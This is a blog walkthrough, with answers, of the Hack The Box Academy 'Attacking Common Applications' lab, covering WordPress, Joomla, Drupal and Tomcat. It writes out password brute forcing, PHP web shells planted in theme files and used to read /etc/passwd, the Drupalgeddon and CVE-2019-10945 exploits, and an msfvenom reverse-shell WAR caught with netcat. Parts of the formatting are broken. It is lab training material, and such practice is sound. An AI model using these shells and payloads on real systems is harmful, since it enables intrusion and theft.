# HTB Labs: Part 11 - Attacking Common Applications - Full Solutions

source: https://3bdo-fathi.github.io/posts/htb-academy-part-11-attacking-common-applications/

Series navigation (top of a post). Styles live in assets/css/editorial.css 

Welcome to Part 11 of our hands-on walkthrough series covering the Hack The Box (HTB) Academy Certified Penetration Testing Specialist (CPTS) track. This series breaks down offensive tradecraft from initial enumeration to privilege escalation, network pivoting, and Active Directory exploitation, focused on underlying mechanics and practical remediation.

In this installment, we conduct an exhaustive technical deep-dive into Attacking Common Applications (Tier II • Medium • Offensive). We break down the underlying mechanics of exploiting ubiquitous enterprise applications including Apache Tomcat, Jenkins, Splunk, Drupal, Joomla, and WordPress, dissect hands-on offensive vectors, analyze realistic defensive telemetry, and walk through the lab exercises step-by-step with practical methodology notes.

## Module Specifications & Target Architecture

| Attribute | Specification |

| Module Name | Attacking Common Applications |

| Official HTB Academy Track | https://academy.hackthebox.com/module/113 |

| Curriculum Tier & Difficulty | Tier II • Medium |

| Certification Pathway | HTB Certified Penetration Testing Specialist (CPTS) (Part 11 of 41) |

| Author & Technical Attribution | Abdulrahman M. Fathi (0x3bdo) |

| Content Focus | Hands-on Walkthrough & Remediation |

## Key Technical Takeaways

- Application Profiling: Identifies deployed web application packages, plugins, themes, and framework versions through fingerprinting.

- Tomcat Manager Exploitation: Authenticates with default or brute-forced credentials and uploads malicious WAR packages to achieve RCE.

- Jenkins Script Console Abuse: Leverages administrative Groovy script consoles to execute OS commands under the Jenkins daemon context.

- CMS Exploitation: Weaponizes known CVEs in Drupal (Drupalgeddon), WordPress, and Joomla to achieve arbitrary file uploads.

- Credential Harvesting: Dissects application configuration files, database connections, and encrypted keystores to uncover enterprise credentials.

## Executive Summary & Assessment Scope

Modern organizations deploy a diverse array of off-the-shelf and open-source applications to manage builds, monitor infrastructure, and deliver web content. These applications often possess extensive administrative capabilities and run with elevated system privileges.

In this module, we examine offensive tradecraft targeting common enterprise applications: Apache Tomcat, Jenkins automation servers, Splunk enterprise monitors, and content management systems. We exploit management interfaces, deploy malicious packages, execute server-side code, and capture all assessment flags.

## Hands-on Lab Walkthrough & Methodology

### Attacking Common Applications

Lab Question (Page 1): Use what you’ve learned from this section to generate a report with EyeWitness. What is the name of the .db file EyeWitness creates in the inlanefreight_eyewitness folder? (Format: filename.db)

Flag / Answer: `ew.db`

#### Technical Methodology & Exploit Execution:

First, confirm that EyeWitness in installed on your machine. if not –
install with the command: “sudo apt install eyewitness”.
When EyeWitness is installed – run the command:
eyewitness –web -x web_discovery.xml -d
inlanefreight_eyewitness
the input xml file we provided is non-existent for the moment so as expected,
we got:

[img: Figure 1.1 — Lab execution and output verification (Page 1)]

Lab Question (Page 2): What does the header on the title page say when opening the aquatone_report.html page with a web browser? (Format: 3 words, case sensitive)

Flag / Answer: `Pages by Similarity`

#### Technical Methodology & Exploit Execution:

first, we install aquatone with the command

```
1
wget
```

`https://github.com/michenriksen/aquatone/releases/download/v`
1.7.0/aquatone_linux_amd64_1.7.0.zip
then unzip it with the command

```
1
unzip aquatone_linux_amd64_1.7.0.zip
```

after that when running ‘ls’ we should have a file called ‘aquatone’:

[img: Figure 2.1 — Lab execution and output verification (Page 2)]
Figure 2.1 — Lab execution and output verification (Page 2)

[img: Figure 2.2 — Lab execution and output verification (Page 2)]
Figure 2.2 — Lab execution and output verification (Page 2)

[img: Figure 2.3 — Lab execution and output verification (Page 2)]
Figure 2.3 — Lab execution and output verification (Page 2)

#### Technical Methodology & Exploit Execution:

```
1
sudo nmap -p 80,443,8000,8080,8180,8888,10000 --open -oA
```

web_discovery 127.0.0.1
this will scan the localhost and output the results to a file called
web_discovery.xml.

now, before we run aquatone, we need to install chrome (it is not in the formal
guide, but for me running aquatone without it resulted with error).
We will do it with the following commands (for Ubuntu/Debian):

```
1
2
3
4
5
6
7
8
9
wget https://dl.google.com/linux/direct/google-chrome-stable_current_amd64.deb
sudo dpkg -i google-chrome-stable_current_amd64.deb
sudo apt-get install -f
```bash
after that it should do well.
Next, we run the command:

```bash
cat web_discovery.xml | ./aquatone -nmap
```

```
1
2
3
4
5
6
7
8
9
10
11
12
13
14
15
16
17
18
19
20
21
22
23
24
25
26
27
28
29
30
31
32
33
34
35
36
37
38
39
40
41
42
43
44
45
46
47
48
49
to run aquatone on the web_discovery.xml (our nmap output):
```bash

At the end of the running, we get the message:

![Figure 3.1 — Lab execution and output verification (Page 3)](/assets/images/posts/htb-academy/attacking-common-applications/p003_01.jpg)
*Figure 3.1 — Lab execution and output verification (Page 3)*

![Figure 3.2 — Lab execution and output verification (Page 3)](/assets/images/posts/htb-academy/attacking-common-applications/p003_02.jpg)
*Figure 3.2 — Lab execution and output verification (Page 3)*

![Figure 3.3 — Lab execution and output verification (Page 3)](/assets/images/posts/htb-academy/attacking-common-applications/p003_03.jpg)
*Figure 3.3 — Lab execution and output verification (Page 3)*

#### Technical Methodology & Exploit Execution:

realpath aquatone_report.html

copy the full path on the URL and get the result:

![Figure 4.1 — Lab execution and output verification (Page 4)](/assets/images/posts/htb-academy/attacking-common-applications/p004_01.jpg)
*Figure 4.1 — Lab execution and output verification (Page 4)*

![Figure 4.2 — Lab execution and output verification (Page 4)](/assets/images/posts/htb-academy/attacking-common-applications/p004_02.jpg)
*Figure 4.2 — Lab execution and output verification (Page 4)*

![Figure 4.3 — Lab execution and output verification (Page 4)](/assets/images/posts/htb-academy/attacking-common-applications/p004_03.png)
*Figure 4.3 — Lab execution and output verification (Page 4)*

### Content Management Systems (CMS)

> **Lab Question (Page 5)**: Enumerate the host and find a flag.txt flag in an accessible directory.
>
> **Flag / Answer**: `0ptions_ind3xeS_ftw!`
{: .prompt-info }

#### Technical Methodology & Exploit Execution:

first, we will do the 'initial configuration' on vhost
'blog.inlanefreight.local'.
When it's done, we will have to run enumeration on the website files.
For that purpose, we will use a tool called 'dirbuster'.
we install 'dirbuster' directly from GitHub repository with the command:

```bash
git clone
```

`https://gitlab.com/kalilinux/packages/dirbuster.git`
after ‘dirbuster’ is install – we will have the installed directory in our home
directory:

We will ‘cd’ our way inside, and run the .sh file:

A graphic interface should open:

[img: Figure 5.1 — Lab execution and output verification (Page 5)]
Figure 5.1 — Lab execution and output verification (Page 5)

[img: Figure 5.2 — Lab execution and output verification (Page 5)]
Figure 5.2 — Lab execution and output verification (Page 5)

[img: Figure 5.3 — Lab execution and output verification (Page 5)]
Figure 5.3 — Lab execution and output verification (Page 5)

On target URL, we set the vhost address as the target (with http:// of course),
On word list we selected an arbitrary medium sized wordlist installed with the
‘dirbuster’, and we added txt extension (albeit for me it also worked without it).
Then – we Start the run:

After several moments – the results list with possible paths start to fill in: it will
be easier to examine it via Tree view:

On tree view, we will have to open several directory until we reach ‘flag.txt’ file:

(the lack of search option in ‘dirbuster’ is annoying here, for future purpose a
new tool might be considered to use instead of ‘dirbuster’..)
Once we get to flag.txt, we right click it and select ‘Open In Browser’:

The page will be opened in the browser, displaying the result:

[img: Figure 6.1 — Lab execution and output verification (Page 6)]
Figure 6.1 — Lab execution and output verification (Page 6)

[img: Figure 6.2 — Lab execution and output verification (Page 6)]
Figure 6.2 — Lab execution and output verification (Page 6)

[img: Figure 6.3 — Lab execution and output verification (Page 6)]
Figure 6.3 — Lab execution and output verification (Page 6)

[img: Figure 6.4 — Lab execution and output verification (Page 6)]
Figure 6.4 — Lab execution and output verification (Page 6)

Lab Question (Page 7): Perform manual enumeration to discover another installed plugin. Submit the plugin name as the answer (3 words).

Flag / Answer: `wp sitemap page`

#### Technical Methodology & Exploit Execution:

method 1: on the website itself – go to “learn more”:

Then you will see ‘Powered by “WP Sitemap Page”, hovering it will reveal
‘/plugins/wp-sitemap-page’ path, determining it is a plugin.

Method 2:
Run

```
1
curl -s http://blog.inlanefreight.local/?p=1 | grep plugin
```

the desired plugin would be displayed along with other plugins.

[img: Figure 7.1 — Lab execution and output verification (Page 7)]
Figure 7.1 — Lab execution and output verification (Page 7)

[img: Figure 7.2 — Lab execution and output verification (Page 7)]
Figure 7.2 — Lab execution and output verification (Page 7)

[img: Figure 7.3 — Lab execution and output verification (Page 7)]
Figure 7.3 — Lab execution and output verification (Page 7)

[img: Figure 7.4 — Lab execution and output verification (Page 7)]
Figure 7.4 — Lab execution and output verification (Page 7)

Lab Question (Page 8): Find the version number of this plugin. (i.e., 4.5.2)

Flag / Answer: `1.6.4`

#### Technical Methodology & Exploit Execution:

after the wp-sitemap-page was found, we will go to
‘http://blog.inlanefreight.local/wp-content/plugins/wp-sitemap-
page/readme.txt’ path to examine to corresponding readme. The first part of the
path (/wp-content/plugins/) of course should be familiar as it was shown
during the ‘dirbuster’ execution (tree view):

When we get to the readme, we will look for the ‘Stable tag’ field:

[img: Figure 8.1 — Lab execution and output verification (Page 8)]
Figure 8.1 — Lab execution and output verification (Page 8)

[img: Figure 8.2 — Lab execution and output verification (Page 8)]
Figure 8.2 — Lab execution and output verification (Page 8)

### Attacking WordPress

Lab Question (Page 9): Perform user enumeration against http://blog.inlanefreight.local. Aside from admin, what is the other user present?

Flag / Answer: `doug`

#### Technical Methodology & Exploit Execution:

we will use the tool wpscan for this purpose.
First – we need an API token: that can be obtain from ‘https://wpscan.com/’.
All we have to do is register, confirm email, login and claim the provided token
for our made user.
Then – we will use the command:

```
1
2
sudo wpscan --url http://blog.inlanefreight.local --
enumerate --api-token <api-token-value>
```

it is recommended to redirect the output report to some output file as we have
limited use of api-calls:

```
1
2
sudo wpscan --url http://blog.inlanefreight.local --
enumerate --api-token <api-token-value> > output_file
```

when the scan is complete, we will search for the user sections within the
report:

Here we can find 2 users: admin and doug.

[img: Figure 9.1 — Lab execution and output verification (Page 9)]
Figure 9.1 — Lab execution and output verification (Page 9)

Lab Question (Page 10): Perform a login bruteforcing attack against the discovered user. Submit the user’s password as the answer.

Flag / Answer: `jessica1`

#### Technical Methodology & Exploit Execution:

we will use the wpscan tool from previous question to bruteforce
daug password, we will use the command:

```
1
2
sudo wpscan --password-attack xmlrpc -t 20 -U doug -P /usr/share/wordlists/rockyou.txt --url
`http://blog.inlanefreight.local > output_file2`
```

where rockyou.txt is the password list file we use (stored in pwnbox machine),
xmlrpc is the attack type, -t is the amount of threads, -U is the target user, -P is
the path to the password list file, –url is the target url of the WordPress site.

Lab Question: Using the methods shown in this section, find another system user whose login shell is set to /bin/bash.

Flag / Answer: `webadmin`

#### Technical Methodology & Exploit Execution:

We shall use the recently obtained Doug credentials, login to Doug
using the obtained password from last question, (then the website will ask if
the email if correct, so we can confirm it and the website will process with the
login). after that we going to reach Doug dashboard:

On the left side there is a menu, click on ‘Appearance’ and then ‘Theme Editor’:

[img: Figure 10.1 — Lab execution and output verification (Page 10)]
Figure 10.1 — Lab execution and output verification (Page 10)

[img: Figure 10.2 — Lab execution and output verification (Page 10)]
Figure 10.2 — Lab execution and output verification (Page 10)

#### Technical Methodology & Exploit Execution:

system($_GET[0]);
And then we click “Update file”:

The command above allows us to run shell on the server side with the
parameter 0. It can be done either with ‘curl’ command, or the web interface,
in this guide we shall cover both methods:

[img: Figure 11.1 — Lab execution and output verification (Page 11)]
Figure 11.1 — Lab execution and output verification (Page 11)

[img: Figure 11.2 — Lab execution and output verification (Page 11)]
Figure 11.2 — Lab execution and output verification (Page 11)

[img: Figure 11.3 — Lab execution and output verification (Page 11)]
Figure 11.3 — Lab execution and output verification (Page 11)

web interface:
we enter to the browser this url:
`http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=id`

Of course, the ‘we-content/themes’ is the path our themes are stored, and
404.php is within the ‘twentynineteen’ theme.
The ?0=id is our parameter, where ‘0’ is the value we injected to the server side
as the corrupted parameter, and ‘id’ is the test command value.
In the picture above we see it works, but ‘id’ is not the command we need to
get the other user with /bin/bash shell. Now, we need another command,
which would be:

```
1
cat /etc/passwd | grep bash
```

now for the url, with the encoding of space (‘ ‘) to ascii (‘%20’) (space value is
hexadecimal 20 in ascii):
`http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=cat%20/etc/passwd%20`
|%20grep%20bash
(Note, it worked for me even without the URL encoding but entering it plainly
as:
`http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=cat /etc/passwd |`

```
1
grep bash
```

, but the encoding is always a good practice)
We get this:

We have 3 users here which are displayed: root, ubuntu, webadmin.
The answer is the last option.

[img: Figure 12.1 — Lab execution and output verification (Page 12)]
Figure 12.1 — Lab execution and output verification (Page 12)

[img: Figure 12.2 — Lab execution and output verification (Page 12)]
Figure 12.2 — Lab execution and output verification (Page 12)

#### Technical Methodology & Exploit Execution:

```
1
2
curl "http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=cat%20/etc/passwd%20
|%20grep%20bash"
```

Providing the same answer the previous method.
Bonus: I tried to insert a second shell within the theme ‘Twenty Twenty-One’
within the page ‘Theme Functions’ for the parameter ‘testme’:

and I tested it with curl:

It worked.

[img: Figure 13.1 — Lab execution and output verification (Page 13)]
Figure 13.1 — Lab execution and output verification (Page 13)

[img: Figure 13.2 — Lab execution and output verification (Page 13)]
Figure 13.2 — Lab execution and output verification (Page 13)

[img: Figure 13.3 — Lab execution and output verification (Page 13)]
Figure 13.3 — Lab execution and output verification (Page 13)

Lab Question (Page 14): Following the steps in this section, obtain code execution on the host and submit the contents of the flag.txt file in the webroot.

Flag / Answer: `l00k_ma_unAuth_rc3!`

#### Technical Methodology & Exploit Execution:

method 1: we use the exploit from last question: first, we run ‘pwd’
so we know where we are with the command:

```
1
curl "http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=pwd"
```

It tells us we are in the theme ‘twentynineteen’ directory, and the main
directory of this website is ‘blog.inlanefreight.local’ directory – so we search
there, using ‘ls’ command:

```
1
2
curl "http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=ls%20/var/www/blog.i
nlanefreight.local"
```

We see an interesting looking flag file, let’s confirm its readable for anyone with
‘ls -l flag…txt’ command:

```
1
2
curl "http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=ls%20-
l%20/var/www/blog.inlanefreight.local/flag_d8e8fca2dc0f896fd 7cb4cb0031ba249.txt"
```

yes, it is: (r is displayed for all user classes, r is for read permissions)

[img: Figure 14.1 — Lab execution and output verification (Page 14)]
Figure 14.1 — Lab execution and output verification (Page 14)

[img: Figure 14.2 — Lab execution and output verification (Page 14)]
Figure 14.2 — Lab execution and output verification (Page 14)

[img: Figure 14.3 — Lab execution and output verification (Page 14)]
Figure 14.3 — Lab execution and output verification (Page 14)

#### Technical Methodology & Exploit Execution:

```
1
2
curl "http://blog.inlanefreight.local/wp-content/themes/twentynineteen/404.php?0=cat%20/var/www/blog.
inlanefreight.local/flag_d8e8fca2dc0f896fd7cb4cb0031ba249.tx t"
```

the arrow marked line is the flag!
method 2: we are going to use reverse shell, for that we will use ‘metaspoilt’ to
construct a payload – first, we launch the Metasploit with the command:

```
1
msfconsole
```

and when its on we will run the sequence of commands:

```
1
use exploit/unix/webapp/wp_admin_shell_upload
```

then:

```
1
2
3
4
5
set USERNAME doug
set PASSWORD jessica1
set LHOST <attacker-IP>
set RHOSTS <target-IP>
set VHOST blog.inlanefreight.local
```

[img: Figure 15.1 — Lab execution and output verification (Page 15)]
Figure 15.1 — Lab execution and output verification (Page 15)

[img: Figure 15.2 — Lab execution and output verification (Page 15)]
Figure 15.2 — Lab execution and output verification (Page 15)

once we are done, we enter

```
1
exploit
```

(we can enter ‘show options’ first to ensure all the fields are set correctly):
*Note – my attempt to use Metasploit to gain shell to the wordpress server
had failed, I don’t know why. I keep this ‘method 2’ uncompleted in future
case the Metasploit problem will be solved. As for now, use method 1 to get
the answer.

### Joomla - Discovery & Enumeration

Lab Question (Page 17): Fingerprint the Joomla version in use on http://app.inlanefreight.local (Format: x.x.x)

Flag / Answer: `3.10.0`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on vhost
‘app.inlanefreight.local’.
When it is done – we will run the command:

```
1
2
3
curl -s
http://dev.inlanefreight.local/administrator/manifests/files
/joomla.xml | xmllint --format -
```

to initiate Joomla discovery and Footprinting the ‘Joomla’ content and
management system, to be displayed in xml format:

Pay attention that the juma specified version is 3.10.0 (NOT to be confused
with the xml formatting version of 3.6 (extension schema))
*

[img: Figure 17.1 — Lab execution and output verification (Page 17)]
Figure 17.1 — Lab execution and output verification (Page 17)

[img: Figure 17.2 — Lab execution and output verification (Page 17)]
Figure 17.2 — Lab execution and output verification (Page 17)

Lab Question (Page 18): Find the password for the admin user on http://app.inlanefreight.local

Flag / Answer: `turnkey`

#### Technical Methodology & Exploit Execution:

we install the Joomla-bruteforce tool with the command:

```
1
git clone https://github.com/ajnik/joomla-bruteforce.git
```

when done, we go to the git directory (with ‘cd Joomla-bruteforce’ command)
and then run the tool with the command:

```
1
2
sudo python3 joomla-brute.py -u
http://dev.inlanefreight.local -w /usr/share/metasploit-framework/data/wordlists/http_default_pass.txt -usr admin
```

we basically run bruteforce on the admin user from ‘http_default_pass.txt’
wordlist:

Attacking Joomla:

Lab Question: Leverage the directory traversal vulnerability to find a flag in the web root of the http://dev.inlanefreight.local/ Joomla application

Flag / Answer: `j00mla_c0re_d1rtrav3rsal!`

#### Technical Methodology & Exploit Execution:

First, we will do the ‘initial configuration’ on vhost
‘dev.inlanefreight.local’. then , there are 2 methods to proceed with the attack:
Method 1: we will use the server-side interface to obtain shell. (similar to how
we obtained shell on the Webpress section), for more extensive details about
how the method is used to exploit web server, it is recommended to refer to
the last 2 question of the section ‘Attacking Wordpress’, which in principal are
parallel to this question.
*note – this method is not the instructed method to obtain the flag, but I will
present it nonetheless:
First we will go to
`http://dev.inlanefreight.local/administrator/`
in the browser URL:

[img: Figure 18.1 — Lab execution and output verification (Page 18)]
Figure 18.1 — Lab execution and output verification (Page 18)

The credentials we will enter are: admin:admin (the credentials are provided to
us by the module guide), then – we log in.
Upon login we see this interface:

I dont know what is this error but it doesn’t matters, we go to
Extensions→Templates→Styles

[img: Figure 19.1 — Lab execution and output verification (Page 19)]
Figure 19.1 — Lab execution and output verification (Page 19)

[img: Figure 19.2 — Lab execution and output verification (Page 19)]
Figure 19.2 — Lab execution and output verification (Page 19)

[img: Figure 19.3 — Lab execution and output verification (Page 19)]
Figure 19.3 — Lab execution and output verification (Page 19)

#### Technical Methodology & Exploit Execution:

system($_GET[‘maliciousparameter’]);

Then click ‘Save’.
When this is done, we can use curl or the browser to run command and
retrieve data from the server.
The method to locate the flag file were displayed in detail in the parallel
question in the WordPress section, it will not be repeated here. In our purpose,
the flag file was located 2 directories above the present working directory
(‘pwd), and the file name is called
‘flag_6470e394cbf6dab6a91682cc8585059b.txt’.

[img: Figure 20.1 — Lab execution and output verification (Page 20)]
Figure 20.1 — Lab execution and output verification (Page 20)

[img: Figure 20.2 — Lab execution and output verification (Page 20)]
Figure 20.2 — Lab execution and output verification (Page 20)

[img: Figure 20.3 — Lab execution and output verification (Page 20)]
Figure 20.3 — Lab execution and output verification (Page 20)

#### Technical Methodology & Exploit Execution:

```
1
git clone https://github.com/dpgg101/CVE-2019-10945.git
```

then we go our way in (with ‘cd’) to the created CVE-2019-10945 directory.
When we do, we run the command:

```
1
2
python3 CVE-2019-10945.py --url
"http://dev.inlanefreight.local/administrator/" --username admin --password admin --dir /
```

[img: Figure 21.1 — Lab execution and output verification (Page 21)]
Figure 21.1 — Lab execution and output verification (Page 21)

we get the lists of items within the main app directory
(/var/www/blog.inlanefreight.local/flag), and we use the previous method to
extract the flag content from there.
The use of method 1 is more recommended, but as in the question I was
explicitly requested to use the directory traversal vulnerability exploit, I did.

[img: Figure 22.1 — Lab execution and output verification (Page 22)]
Figure 22.1 — Lab execution and output verification (Page 22)

[img: Figure 22.2 — Lab execution and output verification (Page 22)]
Figure 22.2 — Lab execution and output verification (Page 22)

### Drupal - Discovery & Enumeration

Lab Question (Page 23): Identify the Drupal version number in use on http://drupal- qa.inlanefreight.local

Flag / Answer: `7.30`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on the vhosts
‘drupal.inlanefreight.local’ and ‘drupal-qa.inlanefreight.local’.
Then – we run the command:

```
1
2
3
curl -s http://drupal-qa.inlanefreight.local/CHANGELOG.txt |
grep -m2 ""
(curl the address above, path '/CHANGELOG.txt', and display the first 2 lines):
```

The version is displayed.

Attacking Drupal:

Lab Question: Work through all of the examples in this section and gain RCE multiple ways via the various Drupal instances on the target host. When you are done, submit the contents of the flag.txt file in the /var/www/drupal.inlanefreight.local directory.

Flag / Answer: `DrUp@l_drUp@l_3veryWh3Re!`

#### Technical Methodology & Exploit Execution:

First, we will do the ‘initial configuration’ on the vhosts ‘drupal-
dev.inlanefreight.local’ and ‘drupal-qa.inlanefreight.local’.
Then – got to
`http://drupal-qa.inlanefreight.local/`

now, we going to use the exploit ‘Drupalgeddon’ vulnerability (CVE-2014-3704)
to create a user with administrative privileges.
*Note – the other exploits mentioned in the module didn’t work for me. *

[img: Figure 23.1 — Lab execution and output verification (Page 23)]
Figure 23.1 — Lab execution and output verification (Page 23)

#### Technical Methodology & Exploit Execution:

python2.7 drupalgeddon.py -t http://drupal-
qa.inlanefreight.local -u hacker -p pwnd

Success, a new user called ‘hacker’ was created with the password ‘pwnd’.
Let’s login with the obtained credentials:

we successfully logged in to the user.
Let’s confirm it is an admin, we to go ‘People’:

And we observe our user is an administrator.

[img: Figure 24.1 — Lab execution and output verification (Page 24)]
Figure 24.1 — Lab execution and output verification (Page 24)

[img: Figure 24.2 — Lab execution and output verification (Page 24)]
Figure 24.2 — Lab execution and output verification (Page 24)

[img: Figure 24.3 — Lab execution and output verification (Page 24)]
Figure 24.3 — Lab execution and output verification (Page 24)

[img: Figure 24.4 — Lab execution and output verification (Page 24)]
Figure 24.4 — Lab execution and output verification (Page 24)

Then we select ‘modules’:

On modules, make sure ‘PHP filter’ is enabled and save configuration:

Then, we click on permissions:

And we make sure PHP code text format is enabled for administrator:

When we are done, we save the permissions.
When its done, we go to content → add content:

Then we go to ‘basic page’:

[img: Figure 25.1 — Lab execution and output verification (Page 25)]
Figure 25.1 — Lab execution and output verification (Page 25)

[img: Figure 25.2 — Lab execution and output verification (Page 25)]
Figure 25.2 — Lab execution and output verification (Page 25)

[img: Figure 25.3 — Lab execution and output verification (Page 25)]
Figure 25.3 — Lab execution and output verification (Page 25)

[img: Figure 25.4 — Lab execution and output verification (Page 25)]
Figure 25.4 — Lab execution and output verification (Page 25)

[img: Figure 25.5 — Lab execution and output verification (Page 25)]
Figure 25.5 — Lab execution and output verification (Page 25)

[img: Figure 25.6 — Lab execution and output verification (Page 25)]
Figure 25.6 — Lab execution and output verification (Page 25)

#### Technical Methodology & Exploit Execution:

```
1
curl -s http://drupal-qa.inlanefreight.local/node/4?maliciousparameter=pwd | grep
```

encoded
the reason the grep is necessary here, is because in here the output is the
entire html content of the page, and not just the desired output:

[img: Figure 26.1 — Lab execution and output verification (Page 26)]
Figure 26.1 — Lab execution and output verification (Page 26)

[img: Figure 26.2 — Lab execution and output verification (Page 26)]
Figure 26.2 — Lab execution and output verification (Page 26)

[img: Figure 26.3 — Lab execution and output verification (Page 26)]
Figure 26.3 — Lab execution and output verification (Page 26)

[img: Figure 26.4 — Lab execution and output verification (Page 26)]
Figure 26.4 — Lab execution and output verification (Page 26)

#### Technical Methodology & Exploit Execution:

```
1
2
curl -s "http://drupal-qa.inlanefreight.local/node/4?maliciousparameter=ls%20../dru
pal.inlanefreight.local"
```

After a bit of search, we can find the flag within the output:

Now all we have to do is the cat the flag value with the command:

```
1
2
curl -s "http://drupal-qa.inlanefreight.local/node/4?maliciousparameter=cat%20../dr
upal.inlanefreight.local/flag_6470e394cbf6dab6a91682cc858505 9b.txt"
```

*note – filtering didn’t work for me, so a search within the entire output is
required, but it wont take long.

[img: Figure 27.1 — Lab execution and output verification (Page 27)]
Figure 27.1 — Lab execution and output verification (Page 27)

[img: Figure 27.2 — Lab execution and output verification (Page 27)]
Figure 27.2 — Lab execution and output verification (Page 27)

### Servlet Containers/Software Development

Lab Question (Page 28): What version of Tomcat is running on the application located at http://web01.inlanefreight.local:8180?

Flag / Answer: `10.0.10`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on the vhosts ‘app-
dev.inlanefreight.local’ and ‘web01.inlanefreight.local’.
Then, on browser to enter the URL:
`http://web01.inlanefreight.local:8180/docs/`
and immediately the answer shall be revealed:
*not always the tomcat service would be so obvious, we can also use
‘EyeWitness’ (the tool from the first section) to determine the website is
indeed powered by tomcat.

Lab Question: What role does the admin user have in the configuration example?

Flag / Answer: `admin-gui`

#### Technical Methodology & Exploit Execution:

Scan the URL with dirbuster (instructions how to install it were give in
previous section, refer there by searching ‘dirbuster’), you will find the path
‘manager/html’:

[img: Figure 28.1 — Lab execution and output verification (Page 28)]
Figure 28.1 — Lab execution and output verification (Page 28)

Then run

```
1
2
curl http://web01.inlanefreight.local:8180/manager/html |
grep role
```

we will get the following result:

*when running the command without grep, or entering the URL in the browser,
we will find out that there are only 2 roles: ‘admin-gui’ and ‘admin-script’.
The role mentioned is for the user ‘tomcat’ currently, i could not get to the role
of ‘admin’. *

[img: Figure 29.1 — Lab execution and output verification (Page 29)]
Figure 29.1 — Lab execution and output verification (Page 29)

[img: Figure 29.2 — Lab execution and output verification (Page 29)]
Figure 29.2 — Lab execution and output verification (Page 29)

### Attacking Tomcat

Lab Question (Page 30): Perform a login bruteforcing attack against Tomcat manager at http://web01.inlanefreight.local:8180. What is the valid username?

Flag / Answer: `tomcat`

#### Technical Methodology & Exploit Execution:

first, we will do the ‘initial configuration’ on vhost
‘web01.inlanefreight.local’.
Then, we going to use a Metasploit to bruteforce the Tomcat system:
First, we open Metasploit with ‘msfconsole’ command.
When it is done, we select ‘scanner/http/tomcat_mgr_login’ with:

```
1
use scanner/http/tomcat_mgr_login
```

then we set the parameters:

```
1
2
3
4
set VHOST web01.inlanefreight.local
set RPORT 8180
set stop_on_success true
set rhosts <target machine's IP>
```

We confirm with ‘show options’ that all parameters are set properly, and then
hit ‘run’ to begin the bruteforce, after several second, we will hit a login:

[img: Figure 30.1 — Lab execution and output verification (Page 30)]
Figure 30.1 — Lab execution and output verification (Page 30)

[img: Figure 30.2 — Lab execution and output verification (Page 30)]
Figure 30.2 — Lab execution and output verification (Page 30)

Lab Question (Page 31): What is the password?

Flag / Answer: `root`

#### Technical Methodology & Exploit Execution:

the password was obtained via the bruteforce on the question above:

Lab Question: Obtain remote code execution on the `http://web01.inlanefreight.local:8180 Tomcat instance. Find and submit the` contents of tomcat_flag.txt

Flag / Answer: `t0mcat_rc3_ftw!`

#### Technical Methodology & Exploit Execution:

On the last section (tomcat enumeration & discovery) we found the
Path
`http://web01.inlanefreight.local:8180/manager/html`
and we found that upon entering we are required to enter credentials:

[img: Figure 31.1 — Lab execution and output verification (Page 31)]
Figure 31.1 — Lab execution and output verification (Page 31)

[img: Figure 31.2 — Lab execution and output verification (Page 31)]
Figure 31.2 — Lab execution and output verification (Page 31)

So we enter the credentials we found on previous questions (tomcat:root):

And then we Sign in.
The login was successful and we got to the tomcat web application manager:

Where the different running application on the web-server are displayed for us
(with different operations we can run on any on them).
And where we can deploy new applications:

[img: Figure 32.1 — Lab execution and output verification (Page 32)]
Figure 32.1 — Lab execution and output verification (Page 32)

[img: Figure 32.2 — Lab execution and output verification (Page 32)]
Figure 32.2 — Lab execution and output verification (Page 32)

[img: Figure 32.3 — Lab execution and output verification (Page 32)]
Figure 32.3 — Lab execution and output verification (Page 32)

#### Technical Methodology & Exploit Execution:

`msfvenom -p java/jsp_shell_reverse_tcp LHOST=<pwnbox IP>`
LPORT=<listening port> -f war > backup.war
after several seconds, we will get the output:

Let’s confirm the output file backup.war exists:

The next step is to deploy the file on the web application manager, for that on
WAR file to deploy, we select browse:

Then we go to home directory (or wherever else we have saved the file):

[img: Figure 33.1 — Lab execution and output verification (Page 33)]
Figure 33.1 — Lab execution and output verification (Page 33)

[img: Figure 33.2 — Lab execution and output verification (Page 33)]
Figure 33.2 — Lab execution and output verification (Page 33)

[img: Figure 33.3 — Lab execution and output verification (Page 33)]
Figure 33.3 — Lab execution and output verification (Page 33)

[img: Figure 33.4 — Lab execution and output verification (Page 33)]
Figure 33.4 — Lab execution and output verification (Page 33)

#### Technical Methodology & Exploit Execution:

```
1
nc -lv 10.10.15.188 4443
```

where 10.10.15.188 is the pwnbox IP , and 4443 is the listening port, the same
parameters used for the backup.war payload, as it is the client that connects to
us.

[img: Figure 34.1 — Lab execution and output verification (Page 34)]
Figure 34.1 — Lab execution and output verification (Page 34)

[img: Figure 34.2 — Lab execution and output verification (Page 34)]
Figure 34.2 — Lab execution and output verification (Page 34)

[img: Figure 34.3 — Lab execution and output verification (Page 34)]
Figure 34.3 — Lab execution and output verification (Page 34)

[img: Figure 34.4 — Lab execution and output verification (Page 34)]
Figure 34.4 — Lab execution and output verification (Page 34)

#### Technical Methodology & Exploit Execution:

```
1
find / -type f -name tomcat_flag.txt 2>/dev/null
```

the command will search for the tomcat_flag.txt, while disregarding error,
when found – it will display the path where the flag is found
*note: the command works only on the netcat shell, not on the webshell.

Once we know the path, all we have to do is to cat the path (in this shell it
might be required to stop it and start another session because ctrl+c wont stop
the search but the entire netcat session),
We will use the command

```
1
cat /opt/tomcat/apache-tomcat-10.0.10/webapps/tomcat_flag.txt
```

[img: Figure 35.1 — Lab execution and output verification (Page 35)]
Figure 35.1 — Lab execution and output verification (Page 35)

[img: Figure 35.2 — Lab execution and output verification (Page 35)]
Figure 35.2 — Lab execution and output verification (Page 35)

[img: Figure 35.3 — Lab execution and output verification (Page 35)]
Figure 35.3 — Lab execution and output verification (Page 35)

[img: Figure 35.4 — Lab execution and output verification (Page 35)]
